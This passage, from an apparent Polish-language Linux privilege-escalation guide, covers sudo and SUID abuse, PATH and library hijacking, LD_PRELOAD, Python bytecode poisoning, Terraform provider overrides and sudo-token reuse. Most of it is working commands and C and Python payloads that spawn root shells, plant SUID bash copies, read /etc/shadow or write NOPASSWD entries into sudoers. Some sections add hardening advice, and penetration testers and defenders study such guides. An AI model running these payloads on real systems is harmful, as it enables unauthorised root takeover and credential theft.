    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Zasady haseł

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Znane hasła

Jeśli **znasz jakieś hasło** do środowiska, **spróbuj zalogować się jako każdy użytkownik** przy użyciu tego hasła.

### <span class="translation-source-anchor" id="su-brute"></span>Brute-force z użyciem su

Jeśli nie przeszkadza Ci generowanie dużego szumu, a na komputerze są dostępne pliki binarne `su` i `timeout`, możesz spróbować przeprowadzić atak brute-force na użytkownika za pomocą narzędzia [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
Narzędzie [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) z parametrem `-a` również próbuje przeprowadzić atak brute-force na użytkowników.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Nadużycia związane z zapisywalnym PATH

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Jeśli okaże się, że możesz **zapisywać w którymś katalogu ze zmiennej $PATH** , być może uda Ci się eskalować uprawnienia przez **utworzenie backdoora w zapisywalnym katalogu** pod nazwą polecenia, które zostanie wykonane przez innego użytkownika (najlepiej roota) i które **nie zostanie załadowane z katalogu znajdującego się wcześniej** niż Twój zapisywalny katalog w zmiennej $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO i SUID

Możesz mieć uprawnienia do wykonania jakiegoś polecenia za pomocą sudo albo może ono mieć ustawiony bit suid. Sprawdź to poleceniem:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Niektóre **nieoczekiwane polecenia pozwalają odczytywać lub zapisywać pliki, a nawet wykonywać inne polecenia**.<sup>[[8]](#references)</sup> Na przykład:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Konfiguracja sudo może pozwalać użytkownikowi na wykonanie niektórych poleceń z uprawnieniami innego użytkownika bez znajomości jego hasła.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

W tym przykładzie użytkownik `demo` może uruchomić `vim` jako `root`. Uzyskanie powłoki jest teraz proste: wystarczy dodać klucz SSH do katalogu roota albo wywołać `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Nieujęte w cudzysłów porównanie w Bashu w skrypcie sudo

W Bashu prawa strona wyrażenia `[[ "$protected" == $candidate ]]` jest wzorcem. Jeśli skrypt sudo z uprawnieniami roota przypisuje wartość zmiennej `candidate` na podstawie pliku kontrolowanego przez wywołującego, wartość taka jak `prefix*` może pasować do początku chronionego ciągu. Różne ścieżki sukcesu i błędu mogą wtedy ujawnić informacje o prefiksie. Jeśli zamierzone jest dokładne dopasowanie, ujmij prawą stronę w cudzysłów (`[[ "$protected" == "$candidate" ]]`). Zanim uznasz nieujęte w cudzysłów porównanie za podatne na wykorzystanie, sprawdź rzeczywiste argumenty sudo, pochodzenie danych wejściowych oraz obserwowalne zachowanie poszczególnych gałęzi. W [podręczniku GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) opisano działanie wzorców.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Pliki projektów PrusaSlicer uruchamiane przez sudo

Nieograniczone uprawnienie sudo z dostępem do roota dla `prusaslicer` lub `prusa-slicer` wymaga weryfikacji, jeśli użytkownik może wybrać projekt `.3mf` do pocięcia. Projekt może zawierać skrypt przetwarzania końcowego uruchamiany podczas eksportowania G-code; odpowiednio spreparowane projekty mogły wykonywać polecenia w PrusaSlicerze do wersji 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Zanim uznasz, że możliwe jest przekroczenie granicy uprawnień, sprawdź faktyczną regułę sudo, wersję programu i poprawki dostawcy, źródło projektu oraz to, czy odpowiednia ścieżka eksportu jest uruchamiana. Stały argument projektu lub skuteczna polityka `NOEXEC` mogą zmienić wynik. Samo stwierdzenie, że slicer jest zainstalowany, nie dowodzi istnienia ścieżki eskalacji uprawnień.

### SETENV

Ta dyrektywa pozwala użytkownikowi **ustawić zmienną środowiskową** podczas wykonywania polecenia:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Ten przykład, **oparty na maszynie HTB Admirer**, był **podatny** na **przejęcie PYTHONPATH** , co umożliwiało załadowanie dowolnej biblioteki Pythona podczas wykonywania skryptu z uprawnieniami roota:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Zatruwanie zapisywalnego `__pycache__` / `.pyc` w importach Pythona dozwolonych przez sudo

Jeśli **skrypt Pythona dozwolony przez sudo** importuje moduł, którego katalog pakietu zawiera **zapisywalny katalog `__pycache__`**, być może uda ci się podmienić buforowany plik `.pyc` i uzyskać wykonanie kodu jako uprzywilejowany użytkownik przy następnym imporcie.<sup>[[30]](#references)</sup>

- Dlaczego to działa:
  - CPython przechowuje bufory kodu bajtowego w `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - Interpreter sprawdza **nagłówek** (sygnaturę magiczną oraz metadane znacznika czasu lub skrótu powiązane ze źródłem), a następnie wykonuje obiekt kodu w formacie marshal zapisany za tym nagłówkiem.
  - Jeśli możesz **usunąć i utworzyć ponownie** buforowany plik, ponieważ katalog jest zapisywalny, nadal możesz podmienić plik `.pyc` należący do roota, który sam w sobie nie jest zapisywalny.
- Typowy scenariusz:
  - `sudo -l` pokazuje skrypt lub wrapper Pythona, który możesz uruchomić jako root.
  - Ten skrypt importuje lokalny moduł z `/opt/app/`, `/usr/local/lib/...` itp.
  - Katalog `__pycache__` importowanego modułu jest zapisywalny przez twojego użytkownika lub przez wszystkich.

Szybkie rozpoznanie:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Jeśli możesz sprawdzić uprzywilejowany skrypt, ustal, które moduły są importowane, oraz ścieżkę ich bufora:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Procedura wykorzystania:

1. Uruchom raz skrypt dozwolony przez sudo, aby Python utworzył prawidłowy plik bufora, jeśli jeszcze nie istnieje.
2. Odczytaj pierwsze 16 bajtów z prawidłowego pliku `.pyc` i użyj ich ponownie w zatrutym pliku.
3. Skompiluj obiekt kodu z ładunkiem, przekaż go do `marshal.dumps(...)`, usuń oryginalny plik bufora i utwórz go ponownie, łącząc oryginalny nagłówek ze swoim złośliwym kodem bajtowym.
4. Ponownie uruchom skrypt dozwolony przez sudo, aby import wykonał Twój ładunek jako root.

Ważne uwagi:

- Ponowne użycie oryginalnego nagłówka jest kluczowe, ponieważ Python porównuje metadane pamięci podręcznej z plikiem źródłowym, a nie sprawdza, czy zawartość kodu bajtowego rzeczywiście odpowiada źródłu.
- Jest to szczególnie przydatne, gdy plik źródłowy należy do roota i nie można go zapisywać, ale można zapisywać w zawierającym go katalogu `__pycache__`.
- `PYTHONDONTWRITEBYTECODE=1` i `python -B` powstrzymują Pythona przed zapisywaniem nowych plików `.pyc`; **nie** powstrzymują go jednak przed wczytaniem już istniejącej, prawidłowej pamięci podręcznej, którą zastąpił atakujący. Kluczową granicą jest to, czy użytkownik o niższych uprawnieniach może podmienić pamięć podręczną, którą zaakceptuje import wykonywany z wyższymi uprawnieniami. Przed wczytaniem buforowanego kodu bajtowego Python sprawdza metadane znacznika czasu i rozmiaru albo skrótu. Zobacz [dokumentację importowania w Pythonie](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) i [dokumentację wiersza poleceń](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Minimalna forma weryfikacji koncepcji:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Upewnij się, że żaden katalog w ścieżce importu Pythona używanej z wyższymi uprawnieniami nie jest zapisywalny przez użytkowników o niższych uprawnieniach, w tym `__pycache__`.
- Sprawdź właścicieli i uprawnienia katalogów pamięci podręcznej, w tym istniejących plików `.pyc`. Wyłączenie zapisu kodu bajtowego może ograniczyć tworzenie nowych plików pamięci podręcznej, ale nie unieszkodliwia istniejącej pamięci podręcznej, którą można podmienić.
- Traktuj zapisywalne lokalne moduły Pythona i zapisywalne katalogi pamięci podręcznej tak samo jak zapisywalne skrypty powłoki lub biblioteki współdzielone wykonywane przez roota.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV zachowany przez sudo env_keep → powłoka roota

Jeśli sudoers zachowuje `BASH_ENV` (np. `Defaults env_keep+="ENV BASH_ENV"`), możesz wykorzystać zachowanie Basha podczas uruchamiania nieinteraktywnego, aby wykonać dowolny kod jako root przy wywołaniu dozwolonego polecenia.<sup>[[24]](#references)</sup>

- Dlaczego to działa: w przypadku powłok nieinteraktywnych Bash przetwarza `$BASH_ENV` i dołącza wskazany plik przed uruchomieniem skryptu docelowego. Wiele reguł sudo zezwala na uruchomienie skryptu lub opakowującej go powłoki. Jeśli sudo zachowuje `BASH_ENV`, plik zostaje dołączony z uprawnieniami roota.<sup>[[23]](#references)</sup>

- Requirements:
  - Reguła sudo, którą możesz uruchomić (dowolny cel wywołujący nieinteraktywnie `/bin/bash` albo dowolny skrypt Bash).
  - `BASH_ENV` znajduje się w `env_keep` (sprawdź za pomocą `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Usuń `BASH_ENV` (i `ENV`) z `env_keep`; preferuj `env_reset`.
  - Unikaj opakowujących powłok dla poleceń dozwolonych przez sudo; używaj minimalnych plików binarnych.
  - Rozważ rejestrowanie operacji wejścia/wyjścia przez sudo i alerty, gdy używane są zachowane zmienne środowiskowe.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform przez sudo z zachowanym HOME (!env_reset)

Gdy sudo pozwala uruchomić Terraform jako użytkownik o wyższych uprawnieniach, `!env_reset` jest wskazówką, by sprawdzić, które zmienne środowiskowe są faktycznie zachowywane przez daną regułę. Zanim uznasz zapisywalny przez wywołującego plik `.terraformrc` lub `terraform.rc` za aktywną konfigurację CLI, ustal efektywną wartość `HOME` lub `TF_CLI_CONFIG_FILE`. Wpis `provider_installation.dev_overrides` ma znaczenie tylko wtedy, gdy ustalone polecenie Terraform wczytuje danego providera, a wywołujący może umieścić jego plik wykonywalny w wybranym katalogu.<sup>[[25]](#references)</sup>

- Skieruj wymaganego dostawcę do zapisywalnego katalogu i umieść tam złośliwą wtyczkę nazwaną tak jak dostawca (np. `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform nie przejdzie uzgadniania protokołu wtyczki Go, ale przed zakończeniem działania wykona ładunek jako root, pozostawiając po sobie powłokę SUID.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Nadpisywanie TF_VAR + obejście walidacji dowiązań symbolicznych

Zmienne Terraform można przekazywać za pomocą zmiennych środowiskowych `TF_VAR_<name>`, jeśli dana reguła sudo je zachowuje. Odczyt przez dowiązanie symboliczne źródła **read** wymaga również dostawcy, który podąża za dowiązaniem i kopiuje chroniony wynik do miejsca docelowego, które może odczytać użytkownik wywołujący. Zapis przez dowiązanie symboliczne miejsca docelowego **write** wymaga osobno wpisu miejsca docelowego kontrolowanego przez użytkownika wywołującego oraz uprzywilejowanego dostawcy, który podąża za nim podczas zapisu; późniejsze zadanie zaplanowane jest tylko jednym z możliwych skutków. Przed sprawdzeniem którejkolwiek z tych ścieżek przeanalizuj dokładne uprawnienia sudo, odpowiednie pliki `.tf`, wybraną konfigurację CLI i właścicieli ścieżek za pomocą poleceń tylko do odczytu, takich jak `sudo -l`, `stat` i `readlink`. Słabe walidacje leksykalne, takie jak `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")`, nie rozwiązują dowiązań symbolicznych:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform rozwiązuje dowiązanie symboliczne i kopiuje rzeczywisty plik `/root/root.txt` do miejsca docelowego, które może odczytać atakujący. Tę samą metodę można zastosować, aby **zapisywać** w uprzywilejowanych ścieżkach, tworząc wcześniej dowiązania symboliczne w miejscu docelowym (np. wskazujące ścieżkę docelową dostawcy do katalogu `/etc/cron.d/`).

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>wymaga terminala / !wymaga terminala

W niektórych starszych dystrybucjach sudo może być skonfigurowane z opcją `requiretty`, która wymusza uruchamianie sudo wyłącznie z interaktywnego terminala TTY. Jeśli ustawiono `!requiretty` (lub tej opcji nie ma), sudo można uruchamiać z kontekstów nieinteraktywnych, takich jak powłoki zwrotne, zadania cron czy skrypty.

```bash
Defaults !requiretty
```

Samo w sobie nie jest to bezpośrednia podatność, ale poszerza zakres sytuacji, w których można nadużyć reguł sudo bez potrzeby korzystania z pełnego PTY.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / niebezpieczny secure_path → przejęcie PATH

Jeśli `sudo -l` pokazuje `env_keep+=PATH` lub `secure_path` zawierający wpisy zapisywalne przez atakującego (np. `/home/<user>/bin`), niekwalifikowane polecenie zewnętrzne w dozwolonym przez sudo celu może zostać przesłonięte.<sup>[[3]](#references)</sup> Brak efektywnego `secure_path` również warto sprawdzić, **jeśli** środowisko sudo dla danego polecenia zachowuje wartość zmiennej `PATH` kontrolowaną przez użytkownika wywołującego; sam brak tej opcji nie dowodzi, że tak jest. Odczytaj dozwolony skrypt, nie uruchamiając go, a następnie sprawdź dokładną regułę RunAs i argumentów, efektywną ścieżkę wyszukiwania poleceń oraz wcześniejszy katalog, który jest zapisywalny i można do niego przejść, a który zawiera nazwę polecenia. Uwierzytelnianie, `NOEXEC`, wbudowane polecenia powłoki i bezwzględne ścieżki poleceń mogą zmienić wynik.

- Wymagania: reguła sudo (często `NOPASSWD`) uruchamiająca skrypt lub plik binarny, który wywołuje polecenia bez bezwzględnych ścieżek (`free`, `df`, `ps` itd.), oraz zapisywalny wpis PATH przeszukiwany jako pierwszy.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Wykonywanie poleceń przez sudo z pominięciem ścieżek
**Przejdź** do odczytu innych plików lub użyj **dowiązań symbolicznych**. Na przykład w pliku sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Jeśli użyto **symbolu wieloznacznego** (\*), jest to jeszcze łatwiejsze:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Środki zaradcze**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Polecenie sudo/plik binarny SUID bez ścieżki do polecenia

Jeśli **uprawnienie sudo** zostanie przyznane pojedynczemu poleceniu **bez podania ścieżki**: _hacker10 ALL= (root) less_ , można to wykorzystać, zmieniając zmienną PATH.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Tej techniki można użyć również wtedy, gdy plik binarny **suid** **uruchamia inne polecenie bez podania jego ścieżki (zawsze sprawdzaj za pomocą** _**strings**_ **zawartość podejrzanego pliku binarnego SUID)**.

[Przykładowe ładunki do uruchomienia.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Plik binarny SUID ze ścieżką do polecenia

Jeśli plik binarny **suid** **uruchamia inne polecenie, podając jego ścieżkę**, możesz spróbować **wyeksportować funkcję** o nazwie takiej jak polecenie wywoływane przez plik suid.

Na przykład, jeśli plik binarny suid wywołuje _**/usr/sbin/service apache2 start**_ , spróbuj utworzyć funkcję i ją wyeksportować:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Następnie, gdy wywołasz plik binarny suid, funkcja zostanie uruchomiona.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Własne nakładki SUID na polecenie cp

Narzędzie SUID należące do roota, które przyjmuje ścieżki źródłową i docelową, może przekraczać dwie różne granice zaufania. Jeśli tworzy polecenie powłoki na podstawie któregokolwiek z argumentów (na przykład przekazuje skonstruowane polecenie `cp` do `system()`), metaznaki powłoki mogą uruchomić inne polecenie z efektywnymi uprawnieniami tego programu. Nawet jeśli bezpiecznie wywołuje `cp`, bez użycia powłoki, nieograniczona ścieżka docelowa może umożliwić dowolny zapis z podwyższonymi uprawnieniami, na przykład do plików takich jak `/etc/passwd`. Sprawdź obsługę argumentów przez nakładkę, sposób działania efektywnego UID, ograniczenia dotyczące ścieżki docelowej oraz to, czy kopiowany plik zachowuje zawartość kontrolowaną przez wywołującego; ogólny błąd `cp` ani sam bit SUID nie dowodzą, że możliwa jest którakolwiek z tych dróg. Przed jakimikolwiek ręcznymi testami sprawdź plik binarny i uprawnienia bez ingerencji w system.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Skrypt zapisywalny przez użytkownika, uruchamiany przez nakładkę SUID

Częstą błędną konfiguracją własnych aplikacji jest należąca do roota nakładka w postaci pliku binarnego SUID, która uruchamia skrypt, podczas gdy sam skrypt może być modyfikowany przez użytkowników o niskich uprawnieniach.

Typowy schemat:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Jeśli plik `/usr/local/bin/backup.sh` jest zapisywalny, możesz dopisać polecenia ładunku, a następnie uruchomić nakładkę SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Szybkie sprawdzenia:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Ta ścieżka ataku jest szczególnie częsta w nakładkach do „konserwacji” i „kopii zapasowych” umieszczanych w `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD i **LD_LIBRARY_PATH**

Zmienna środowiskowa **LD_PRELOAD** służy do wskazania jednej lub kilku bibliotek współdzielonych (plików .so), które mają zostać załadowane przez program ładujący przed wszystkimi innymi, w tym przed standardową biblioteką C (`libc.so`). Proces ten nazywa się wstępnym ładowaniem biblioteki.

Aby jednak zachować bezpieczeństwo systemu i zapobiec wykorzystaniu tej funkcji, zwłaszcza w przypadku plików wykonywalnych **suid/sgid** , system wymusza określone warunki:

- Program ładujący ignoruje **LD_PRELOAD** w przypadku plików wykonywalnych, dla których rzeczywisty identyfikator użytkownika (_ruid_) różni się od efektywnego identyfikatora użytkownika (_euid_).
- W przypadku plików wykonywalnych suid/sgid wstępnie ładowane są wyłącznie biblioteki znajdujące się w standardowych ścieżkach i również oznaczone jako suid/sgid.

Do eskalacji uprawnień może dojść, jeśli możesz wykonywać polecenia za pomocą `sudo`, a wynik polecenia `sudo -l` zawiera wpis **env_keep+=LD_PRELOAD**. Ta konfiguracja pozwala zachować zmienną środowiskową **LD_PRELOAD** i rozpoznawać ją nawet podczas wykonywania poleceń za pomocą `sudo`, co może prowadzić do uruchomienia dowolnego kodu z podwyższonymi uprawnieniami.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Zapisz jako **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Następnie **skompiluj go** za pomocą:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Na koniec **eskaluj uprawnienia** , uruchamiając

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Podobny sposób eskalacji uprawnień można wykorzystać, jeśli atakujący kontroluje zmienną środowiskową **LD_LIBRARY_PATH** , ponieważ kontroluje ścieżkę, w której będą wyszukiwane biblioteki.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Plik binarny SUID – wstrzykiwanie .so

W przypadku napotkania nietypowego pliku binarnego z uprawnieniami **SUID** warto sprawdzić, czy prawidłowo ładuje pliki **.so** . Można to sprawdzić, uruchamiając następujące polecenie:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Na przykład błąd taki jak _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ może wskazywać na możliwość wykorzystania luki.

Aby to wykorzystać, należy utworzyć plik C, na przykład _"/path/to/.config/libcalc.c"_, zawierający następujący kod:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Po skompilowaniu i uruchomieniu ten kod ma na celu podniesienie uprawnień poprzez zmianę uprawnień do plików i uruchomienie powłoki z podwyższonymi uprawnieniami.

Skompiluj powyższy plik C do pliku obiektu współdzielonego (.so), używając:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Na koniec uruchomienie podatnego pliku binarnego SUID powinno wywołać exploit, potencjalnie umożliwiając przejęcie kontroli nad systemem.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Przejęcie obiektu współdzielonego

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Skoro znaleźliśmy już plik binarny SUID ładujący bibliotekę z katalogu, w którym możemy zapisywać, utwórzmy w tym katalogu bibliotekę o wymaganej nazwie:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Jeśli pojawi się błąd, taki jak

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

oznacza to, że wygenerowana biblioteka musi zawierać funkcję o nazwie `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) to starannie opracowana lista plików binarnych systemu Unix, które atakujący może wykorzystać do obejścia lokalnych ograniczeń bezpieczeństwa. [**GTFOArgs**](https://gtfoargs.github.io/) to podobna lista przypadków, w których można **wstrzykiwać wyłącznie argumenty** do polecenia.

Projekt gromadzi informacje o legalnych funkcjach plików binarnych systemu Unix, które można wykorzystać do wyjścia z ograniczonych powłok, eskalacji lub utrzymania podwyższonych uprawnień, przesyłania plików, uruchamiania powłok nasłuchujących i zwrotnych oraz wykonywania innych zadań po uzyskaniu dostępu.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Jeśli masz dostęp do `sudo -l`, możesz użyć narzędzia [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo), aby sprawdzić, czy potrafi ono znaleźć sposób na wykorzystanie którejkolwiek reguły sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Ponowne użycie tokenów sudo

Jeśli masz **dostęp do sudo** , ale nie znasz hasła, możesz eskalować uprawnienia, **czekając na wykonanie polecenia sudo, a następnie przejmując token sesji**.<sup>[[18]](#references)</sup>

Wymagania eskalacji uprawnień:

- Masz już powłokę jako użytkownik „_sampleuser_”
- „_sampleuser_” użył **`sudo`** do wykonania polecenia w ciągu **ostatnich 15 minut** (domyślnie taki jest czas ważności tokenu sudo, który pozwala używać `sudo` bez ponownego podawania hasła)
- `cat /proc/sys/kernel/yama/ptrace_scope` zwraca 0
- `gdb` jest dostępne (możesz je przesłać)

(Możesz tymczasowo włączyć `ptrace_scope` za pomocą `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` albo trwale, modyfikując `/etc/sysctl.d/10-ptrace.conf` i ustawiając `kernel.yama.ptrace_scope = 0`)

Jeśli wszystkie te wymagania są spełnione, **możesz eskalować uprawnienia, używając:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **Pierwszy exploit** (`exploit.sh`) utworzy plik binarny `activate_sudo_token` w katalogu _/tmp_. Możesz go użyć, aby **aktywować token sudo w swojej sesji** (nie otrzymasz automatycznie powłoki roota; wykonaj `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **Drugi exploit** (`exploit_v2.sh`) utworzy w katalogu _/tmp_ powłokę sh **należącą do roota i z ustawionym bitem setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Trzeci exploit** (`exploit_v3.sh`) **utworzy plik sudoers** , który sprawi, że **tokeny sudo będą wieczne, a wszyscy użytkownicy będą mogli używać sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<NazwaUżytkownika>

Jeśli masz **uprawnienia do zapisu** w tym folderze lub w którymkolwiek z utworzonych w nim plików, możesz użyć pliku binarnego [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools), aby **utworzyć token sudo dla użytkownika i identyfikatora PID**.\
Na przykład, jeśli możesz nadpisać plik _/var/run/sudo/ts/sampleuser_ i masz powłokę tego użytkownika o PID 1234, możesz **uzyskać uprawnienia sudo** bez znajomości hasła, wykonując:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Plik `/etc/sudoers` i pliki w katalogu `/etc/sudoers.d` konfigurują, kto i w jaki sposób może używać `sudo`. Domyślnie te pliki **mogą być odczytywane wyłącznie przez użytkownika root i grupę root**.\
**Jeśli** możesz **odczytać** ten plik, możesz **uzyskać interesujące informacje**, a jeśli możesz **zapisywać** w dowolnym pliku, będziesz w stanie **eskalować uprawnienia**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Jeśli możesz zapisywać, możesz nadużyć tego uprawnienia

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Inny sposób na nadużycie tych uprawnień:

```bash
# makes it so every terminal can sudo
